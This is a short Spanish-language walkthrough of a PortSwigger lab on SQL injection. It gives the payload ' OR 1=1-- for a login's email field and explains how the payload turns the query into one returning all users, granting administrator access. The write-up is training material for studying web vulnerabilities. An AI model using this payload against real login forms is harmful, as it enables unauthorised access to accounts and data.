# SQL Injection - 2
*Portswigger*: Lab: SQL injection vulnerability allowing login bypass
 
https://portswigger.net/web-security/sql-injection/lab-login-bypass
 
Guillermo Acquistapace, 07/12/2026
 
## Objetivo

Hay una vulnerabilidad de SQL Injection en el login. Encontrarla y acceder como administrador.
 
## Paso a paso

Al ingresar vemos el panel con los productos.

![Imagen 1](1.png)

Vamos a ver el panel de inicio de sesión en 'My Account'

![Imagen 2](2.png)

Ahora vamos a hacer nuestra SQL Injection.

En el campo de email (suele ser más vulnerable que password porque password puede ser hasheado) vamos a colocar:

`' OR 1=1-- `

![Imagen 3](3.png)

Esto afectaría a una consulta tipo:

SELECT email 
FROM Users
WHERE email = '$email' AND password = '$password';

para que sea:

SELECT email 
FROM Users
WHERE email = '' OR 1=1-- 'AND password = $password

y termina quedando:

SELECT username 
FROM Users
WHERE email = '' OR 1=1;

Lo cual nos devuelve todos los usuarios. Generalmente lo que pasa es que el back termina devolviendo solo el primero, que suele ser el administrador.

![Imagen 4](4.png)